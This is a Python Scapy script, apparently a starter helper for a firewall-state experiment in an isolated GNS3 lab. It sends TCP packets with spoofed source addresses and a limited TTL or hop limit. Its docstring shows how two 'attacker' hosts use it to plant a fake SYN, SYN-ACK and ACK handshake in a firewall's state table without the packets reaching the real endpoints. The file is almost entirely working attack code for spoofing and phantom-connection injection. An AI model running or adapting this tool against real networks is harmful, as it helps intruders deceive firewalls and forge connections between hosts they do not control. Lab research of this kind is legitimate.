#!/usr/bin/env python3
"""
spoof_syn.py - Starter helper for crafting TTL/Hop-Limit-limited spoofed
TCP packets, for a phantom-connection firewall-state experiment run in
an isolated GNS3 lab you control.

This crafts ONE packet per invocation. You run it once from AttackerA
(spoofing the Client) and once from AttackerB (spoofing the Server) to
build up a fake handshake, with --flags and --seq/--ack set so the two
packets look like a consistent exchange to anything tracking TCP state.

Examples
--------
Attacker A: spoof a SYN "from" the real client:
    python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
        --sport 51000 --dport 80 --ttl 3 --flags S --seq 1000

Attacker B: spoof the matching SYN-ACK "from" the real server:
    python3 spoof_syn.py --src 10.0.2.10 --dst 192.168.10.10 \
        --sport 80 --dport 51000 --ttl 3 --flags SA --seq 2000 --ack 1001

Optional final ACK (Attacker A again) to complete the fake handshake:
    python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
        --sport 51000 --dport 80 --ttl 3 --flags A --seq 1001 --ack 2001

IPv6 (use --hlim instead of --ttl, add --v6):
    python3 spoof_syn.py --src fd00:10::10 --dst fd00:2::10 \
        --sport 51000 --dport 80 --hlim 3 --flags S --v6

Notes
-----
- --ttl / --hlim is the whole point: tune it so the packet survives
  exactly far enough to reach the firewall's state table but expires
  before reaching the real endpoint. Verify your real hop count with
  traceroute BEFORE relying on any particular value.
- This only builds and sends one packet; it doesn't sniff replies or
  automate a full run. Wrap repeated calls in your own shell/Python
  driver once you're past manual testing.
"""

import argparse
from scapy.all import IP, IPv6, TCP, send


def build_packet(args):
    tcp_layer = TCP(
        sport=args.sport,
        dport=args.dport,
        flags=args.flags,
        seq=args.seq,
        ack=args.ack,
    )

    if args.v6:
        ip_layer = IPv6(src=args.src, dst=args.dst, hlim=args.hlim)
    else:
        ip_layer = IP(src=args.src, dst=args.dst, ttl=args.ttl)

    return ip_layer / tcp_layer


def main():
    parser = argparse.ArgumentParser(
        description="Craft and send a single TTL/Hop-Limit-limited spoofed TCP packet."
    )
    parser.add_argument("--src", required=True,
                         help="Spoofed source IP (the real client's or server's address)")
    parser.add_argument("--dst", required=True,
                         help="Destination IP (the other real endpoint)")
    parser.add_argument("--sport", type=int, default=51000, help="Source port")
    parser.add_argument("--dport", type=int, default=80, help="Destination port")
    parser.add_argument("--ttl", type=int, default=3,
                         help="IPv4 TTL (ignored if --v6 is set)")
    parser.add_argument("--hlim", type=int, default=3,
                         help="IPv6 Hop Limit (used only if --v6 is set)")
    parser.add_argument("--flags", default="S",
                         help="TCP flags, e.g. S, SA, A, R")
    parser.add_argument("--seq", type=int, default=1000, help="TCP sequence number")
    parser.add_argument("--ack", type=int, default=0, help="TCP ack number")
    parser.add_argument("--count", type=int, default=1,
                         help="Number of times to send this exact packet")
    parser.add_argument("--v6", action="store_true",
                         help="Build an IPv6 packet instead of IPv4")

    args = parser.parse_args()
    pkt = build_packet(args)

    proto = "IPv6" if args.v6 else "IPv4"
    limit_field = f"hlim={args.hlim}" if args.v6 else f"ttl={args.ttl}"
    print(f"[+] Sending {proto} packet ({limit_field}): {pkt.summary()}")
    send(pkt, count=args.count, verbose=True)


if __name__ == "__main__":
    main()
